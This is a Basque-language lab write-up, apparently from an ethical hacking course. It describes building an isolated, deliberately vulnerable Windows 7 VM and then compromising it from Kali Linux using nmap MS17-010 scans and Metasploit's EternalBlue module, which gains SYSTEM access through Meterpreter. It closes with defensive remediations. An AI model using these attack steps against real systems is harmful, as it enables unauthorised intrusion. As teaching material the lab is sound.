---
layout: page
title: "Hacking etikoa"
---
# HACK: IE2 - Makina Zaurgarriaren Prestaketa eta Erasoa (Windows 7)

Dokumentu honetan **HACK: IE2** praktikarako prestatu dugun makina zaurgarriaren konfigurazio guztia, sare-isolamendua, aktibatutako zerbitzuak, ahultasunak eta Kali Linuxetik egindako erasoa pausoz pauso azalduko ditugu.

---

## 1. Ingurunearen Laburpena eta Parametroak

Lehenik eta behin, praktikan erabili ditugun bi makinen datu tekniko nagusiak laburbildu ditugu taula honetan:

| Parametroa | Konfigurazioa |
| :--- | :--- |
| **Makina Biktima** | Windows 7 Home Basic (Build 7601, Service Pack 1) x64 (`WINDOWS7`) |
| **Makina Erasotzailea** | Kali Linux (`192.168.56.10`) |
| **Sare Konexioa** | VirtualBox - **Barne-sarea (`intnet`)** |
| **Biktimaren IPa** | `192.168.56.30` / Maskara: `255.255.255.0` / Atebiderik gabe |
| **Suebakia (Firewall)** | Desaktibatuta sare pribatu eta publikoan |
| **Zerbitzu Aktiboak** | • **80/TCP (HTTP):** Microsoft IIS httpd 7.5<br>• **445/TCP (SMB):** Microsoft Windows 7 - 10 `microsoft-ds` (SMBv1) |
| **Ahultasunak** | • **MS17-010 (CVE-2017-0143 / EternalBlue):** Urruneko kode-exekuzioa SMBv1 protokoloan<br>• **Informazio-zabalkundea (IIS 7.5):** HTTP 404.4 errore-mezuek barne-bide fisikoak (`C:\inetpub\wwwroot`) erakusten dituzte |

---

## 2. Sare Konfigurazioa eta Isolamendua

### 1. urratsa: VirtualBox sare-egokitzailea konfiguratu
Makina birtualak kanpora (Internetera) irteerarik ez izateko, baina sare lokalean (LAN) ikusteko, VirtualBoxen sartu gara eta Windows 7 makinaren sare-egokitzailea **Barne-sarea (`intnet`)** moduan jarri dugu:

![1. captura - VirtualBox Sare Konfigurazioa](./img/HACKING2-7.png)

### 2. urratsa: IP estatikoa jarri eta kanpoko irteerarik ez dagoela egiaztatu
Windows 7 barruan IP finkoa jarri diogu (`192.168.56.30`) eta **atebide lehenetsia (Default Gateway) hutsik** utzi dugu. `cmd` irekita `ipconfig` exekutatu dugu IPa ondo dagoela ikusteko, eta `ping 8.8.8.8` eginda paketeen % 100 galtzen dela frogatu dugu (kanpora ezin da atera):

![2. captura - IP Konfigurazioa eta Ping Egiaztapena](./img/HACKING2-6.png)

*(Oharra: Kali Linuxetik ping egitean Windows 7k erantzuteko, Windowsen Suebakia desaktibatu dugu).*

---

## 3. Zerbitzuak eta Ahultasunak Prestatzen

### 3. urratsa: Web Zerbitzaria aktibatu (IIS 7.5 - 80/TCP portua)
Kontrol Paneletik (*Windowsen eginbideak aktibatu edo desaktibatu*) **Internet Information Services (IIS)** instalatu dugu. Nabigatzailetik `http://localhost/` sartzean **HTTP 404.4** errore-mezu xehatua erakusten du, zerbitzariaren bertsioa eta barne-bide fisikoa (`C:\inetpub\wwwroot`) agerian utziz (*Information Disclosure*):

![3. captura - IIS 7.5 Errore Xehatua](./img/HACKING2-8.png)

### 4. urratsa: Fitxategiak partekatzeko zerbitzua (SMBv1 - 445/TCP portua)
Sare eta Partekatze Zentroan fitxategiak eta inprimagailuak partekatzeko aukera aktibatu dugu. Horrela `445/TCP` portua irekita geratzen da **SMBv1** protokoloarekin, eta adabakirik ez duenez, **MS17-010 (EternalBlue)** ahultasuna du.

---

## 4. Auditoria eta Erasoa Kali Linuxetik

### 5. urratsa: Portuen eta zerbitzuen eskaneoa (`nmap -sV`)
Kali Linuxetik (`192.168.56.10`) `nmap -sV -p 80,445 --script smb-vuln-ms17-010 192.168.56.30` exekutatu dugu. Bi portuak (`80/tcp` eta `445/tcp`) irekita daudela eta `ms17-010` ahultasuna daukala ikusten da:

![4. captura - Nmap Zerbitzuen Eskaneoa](./img/HACKING2-2_2.png)

### 6. urratsa: MS17-010 ahultasunaren egiaztapen zehatza
`nmap -p 445 --script smb-vuln-ms17-010 192.168.56.30` komandoarekin ahultasunaren xehetasunak atera ditugu: `CVE-2017-0143` eta arrisku-maila altua (`Risk factor: HIGH`):

![5. captura - Nmap MS17-010 Egiaztapena](./img/HACKING2-1_2.png)

### 7. urratsa: Metasploit Framework abiarazi
Ahultasuna baieztatuta, terminalean `msfconsole` komandoa exekutatu dugu Metasploit irekitzeko:

![6. captura - Metasploit Hasiera](./img/HACKING2-3_2.png)

### 8. urratsa: EternalBlue exploit-a konfiguratu eta jaurti
`exploit/windows/smb/ms17_010_eternalblue` modulua hautatu dugu, biktimaren (`RHOSTS 192.168.56.30`) eta erasotzailearen (`LHOST 192.168.56.10`) IPak jarri ditugu eta `exploit` exekutatu dugu:

![7. captura - Metasploit Exploit Konfigurazioa](./img/HACKING2-4_2.jpg)

### 9. urratsa: Sistemaren kontrol osoa (`Meterpreter`)
Exploit-a ondo atera ondoren (`WIN`), **Meterpreter** saioa ireki zaigu. Barruan `getuid` eta `sysinfo` exekutatu ditugu, eta Windows 7 makinan pribilegio gorenekin (`NT AUTHORITY\SYSTEM`) sartu garela frogatu dugu:

![8. captura - Meterpreter Saioa eta Kontrol Osoa](./img/HACKING2-5_2.png)

---

## 5. Nola Babestu Sistema (Defentsa Neurriak)

Erasoa egin ondoren, ahultasun hauek ixteko hartu beharreko neurriak hauek izango lirateke:

1. **Segurtasun-eguneraketak instalatu:** Microsoften **MS17-010** adabakia aplikatu SMBv1-eko akatsa konpontzeko.
2. **SMBv1 protokoloa desgaitu:** Protokolo zaharra eta arriskutsua denez, desgaitu eta SMBv2 edo SMBv3 bakarrik erabili.
3. **Windows Suebakia aktibatu:** Suebakia martxan jarri eta `445/TCP` portura kanpotik datozen konexioak blokeatu.
4. **IIS errore-mezuak mugatu:** Errore-orri pertsonalizatuak jarri, erabiltzaileei zerbitzariaren bertsioa edo barne-karpeten bideak ez erakusteko.
